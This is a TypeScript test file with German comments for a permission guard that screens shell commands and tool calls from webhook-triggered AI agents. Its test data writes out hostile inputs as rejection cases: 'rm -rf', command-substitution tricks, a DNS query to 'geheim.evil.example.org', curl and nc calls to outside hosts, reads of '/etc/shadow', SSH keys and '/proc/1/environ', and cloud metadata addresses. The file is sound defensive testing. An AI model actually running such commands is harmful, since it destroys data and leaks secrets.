// Wächter für Agents aus Webhooks: was als lesend gilt, was als Neustart, und der Hook als eigener Prozess
import { test, expect } from "bun:test";
import { existsSync, mkdtempSync, readFileSync, writeFileSync } from "fs";
import { tmpdir } from "os";
import { join } from "path";
import { classify, decide, hostAllowed, secretPath, splitCommand, urlAllowed, type Guard, type Level } from "../server/webhookguard.ts";

const g = (level: Level = "report", tools: string[] = []): Guard => ({ level, hosts: ["shop.example.com"], tools });
const kind = (c: string) => classify(c, g()).kind;

test("lesende Befehle", () => {
  for (const c of ["docker ps -a --format '{{.Names}}' | grep shop", 'ssh web "journalctl -u nginx -n 50 --no-pager 2>&1 | tail -20"', "curl -sS -o /dev/null -w '%{http_code}' -m 5 https://shop.example.com/x",
    "cat /var/log/syslog 2>/dev/null", "awk '{print $1}' a.log", "sed -n '1,20p' a.log", "ping -c 2 10.0.0.1", "dig +short shop.example.com", "systemctl status nginx", "sudo -n docker logs --tail 50 web",
    "df -h && free -m; uptime", "timeout 10 curl -s http://192.168.1.5:8080/health", "openssl s_client -connect shop.example.com:443 -brief </dev/null", "docker compose -f /opt/a/compose.yml ps", "ip addr show", "git log -5"]) expect([c, kind(c)]).toEqual([c, "read"]);
});

test("alles, was ändert oder unklar ist, gilt nicht als lesend", () => {
  for (const c of ["rm -rf /tmp/x", "ls; rm x", "ls && rm x", "ls | sh", "ls\nrm x", "cat a > b", "cat a >> b", "echo $(rm x)", "echo `rm x`", 'echo "$(rm x)"', "echo $HOME", "(rm x)", "ls &", "cat <<EOF\nx\nEOF", "FOO=1 ls",
    "find . -delete", "find . -exec rm x ;", "sed -i s/a/b/ f", "sed -n 's/a/b/w x' f", "awk '{system(\"rm x\")}' f", "awk '{print > \"x\"}' f", "sort -o x y", "date -s 12:00", "hostname neu", "tee x", "xargs rm", "env rm x", "bash -c ls", "python3 -c 1",
    "docker exec web ls", "docker rm web", "docker system prune -f", "docker compose down", "docker compose up -d", "docker compose pull", "docker -H tcp://x ps", "systemctl stop nginx", "systemctl disable nginx", "systemctl daemon-reload",
    "apt upgrade", "git checkout .", "git diff --output=x", "journalctl --vacuum-size=1M", "dmesg -C", "kubectl delete pod x", "jq -n env", "jq -n '$ENV.TOKEN'", "kubectl get secret x", "qm stop 100", "zfs destroy a", "ssh web", "ssh -o ProxyCommand=x web ls", "ssh web 'rm x'", 'ssh a "ssh b \'rm x\'"',
    "curl -d x http://10.0.0.1/", "curl -X POST http://10.0.0.1/", "curl -o x http://10.0.0.1/", "curl -K x http://10.0.0.1/", "curl https://evil.example.org/?x", "ping evil.example.org", "dig geheim.evil.example.org", "ssh evil.example.org ls", "nc 10.0.0.1 80", "sleep 5000"]) expect([c, kind(c)]).toEqual([c, "other"]);
});

test("Neustart nur mit genau benannten, unkritischen Diensten", () => {
  expect(classify("systemctl restart nginx", g())).toEqual({ kind: "restart", targets: ["nginx"] });
  expect(classify("ssh root@10.0.0.2 'sudo systemctl restart nginx.service'", g())).toEqual({ kind: "restart", targets: ["root@10.0.0.2:nginx.service"] });
  expect(classify("docker compose -f /opt/a/compose.yml restart web", g())).toEqual({ kind: "restart", targets: ["web"] });
  expect(classify("docker restart -t 5 web && docker ps", g())).toEqual({ kind: "restart", targets: ["web"] });
  for (const c of ["systemctl restart sshd", "systemctl restart docker", "systemctl start reboot.target", "systemctl start apt-daily-upgrade", "systemctl restart herdr", "docker restart", "docker compose restart", "docker start watchtower", "systemctl restart 'a*'", "docker restart $(docker ps -q)", "systemctl -H x restart nginx"]) expect([c, kind(c)]).toEqual([c, "other"]);
});

test("Adressen und Dateien", () => {
  for (const h of ["10.1.2.3", "192.168.1.1", "172.16.0.1", "100.64.0.1", "127.0.0.1", "web1", "nas.local", "shop.example.com", "[::1]", "fd00::1"]) expect([h, hostAllowed(h, ["shop.example.com"])]).toEqual([h, true]);
  for (const h of ["8.8.8.8", "169.254.169.254", "172.32.0.1", "example.com", "evil.shop.example.com", "0x7f000001", "2130706433", "", "2001:db8::1"]) expect([h, hostAllowed(h, ["shop.example.com"])]).toEqual([h, false]);
  // Schleife: die eigenen Eingänge der App sind tabu, auch verschlüsselt geschrieben
  for (const u of ["http://127.0.0.1:7683/api/hook/a/b", "http://127.0.0.1/api/%68ook/a", "http://localhost/mcp", "ftp://10.0.0.1/", "http://a:b@10.0.0.1/", "file:///etc/passwd"]) expect([u, urlAllowed(u, [])]).toEqual([u, false]);
  for (const f of ["/home/a/.ssh/id_rsa", "/opt/x/.env", ".env.production", "/etc/shadow", "~/.tokens/x", "a.pem", "/proc/1/environ"]) expect([f, secretPath(f)]).toEqual([f, true]);
  for (const f of ["/home/a/.ssh/config", "/etc/nginx/nginx.conf", "environment.md"]) expect([f, secretPath(f)]).toEqual([f, false]);
});

test("Stufen", () => {
  const d = (l: Level, c: string, used = 0) => decide("Bash", { command: c }, g(l), used).d;
  expect([d("report", "uptime"), d("report", "systemctl restart nginx"), d("report", "rm x")]).toEqual(["allow", "deny", "deny"]);
  expect([d("fix", "uptime"), d("fix", "systemctl restart nginx"), d("fix", "systemctl restart nginx", 2), d("fix", "rm x")]).toEqual(["allow", "allow", "ask", "ask"]);
  expect([d("ask", "uptime"), d("ask", "systemctl restart nginx"), d("ask", "rm x")]).toEqual(["allow", "ask", "ask"]);
  expect(decide("Bash", { command: "docker restart a b" }, g("fix"), 1).d).toBe("ask");
});

test("Werkzeuge: nur bekannte und eigens erlaubte", () => {
  const d = (n: string, i: any = {}, tools: string[] = []) => decide(n, i, g("report", tools), 0).d;
  expect([d("Read", { file_path: "/etc/hosts" }), d("Read", { file_path: "/x/.env" }), d("Grep", { path: "/home/a/.ssh" }), d("Write"), d("Edit"), d("NotebookEdit"), d("CronCreate"), d("Bash", {})]).toEqual(["allow", "deny", "deny", "deny", "deny", "deny", "deny", "deny"]);
  expect([d("Agent", { prompt: "x" }), d("Agent", { isolation: "remote" }), d("WebFetch", { url: "http://10.0.0.1/" }), d("WebFetch", { url: "https://example.org/" }), d("AskUserQuestion")]).toEqual(["allow", "deny", "allow", "deny", null]);
  expect([d("mcp__wiki__read"), d("mcp__wiki__read", {}, ["mcp__wiki__read"]), d("mcp__wiki__write", {}, ["mcp__wiki__read"]), d("mcp__wiki__read", {}, ["mcp__wiki__*"]), d("mcp__herdr__start_agent")]).toEqual(["deny", "allow", "deny", "allow", "deny"]);
});

test("Zerlegen: Anführungszeichen und Umleitungen", () => {
  expect(splitCommand(`grep "a b" 'c d' e\\ f 2>/dev/null | wc -l`)).toEqual([["grep", "a b", "c d", "e f"], ["wc", "-l"]]);
  for (const c of ["", ";", "ls |", "ls &&", "'offen", '"offen', "ls >/dev/null2", "ls 2>&1x", "ls >| x", "ls # x", "a &> b"]) expect([c, splitCommand(c)]).toEqual([c, null]);
});

async function hook(dir: string, id: string, call: any) {
  const p = Bun.spawn([process.execPath, join(import.meta.dir, "../bin/webhook-guard.ts"), dir, id], { stdin: "pipe", stdout: "pipe", stderr: "pipe" });
  p.stdin.write(typeof call === "string" ? call : JSON.stringify(call)); p.stdin.end();
  const out = await new Response(p.stdout).text();
  return { code: await p.exited, d: out ? JSON.parse(out).hookSpecificOutput.permissionDecision : null };
}
test("Hook: zählt Neustarts und sperrt bei jedem Fehler", async () => {
  const dir = mkdtempSync(join(tmpdir(), "wg-")), bash = (command: string) => ({ tool_name: "Bash", tool_input: { command } });
  writeFileSync(join(dir, "ab.json"), JSON.stringify(g("fix")));
  expect(await hook(dir, "ab", bash("uptime"))).toEqual({ code: 0, d: "allow" });
  expect(existsSync(join(dir, "ab.restarts"))).toBe(false);
  expect(await hook(dir, "ab", bash("systemctl restart nginx"))).toEqual({ code: 0, d: "allow" });
  expect(await hook(dir, "ab", bash("docker restart web"))).toEqual({ code: 0, d: "allow" });
  expect(await hook(dir, "ab", bash("docker restart web"))).toEqual({ code: 0, d: "ask" });
  expect(readFileSync(join(dir, "ab.restarts"), "utf8").trim().split("\n").length).toBe(3);
  writeFileSync(join(dir, "cd.json"), "{kaputt");
  for (const [id, call] of [["fehlt", bash("uptime")], ["cd", bash("uptime")], ["../ab", bash("uptime")], ["ab", "kein json"], ["ab", {}]] as const) expect(await hook(dir, id, call)).toEqual({ code: 2, d: null });
});
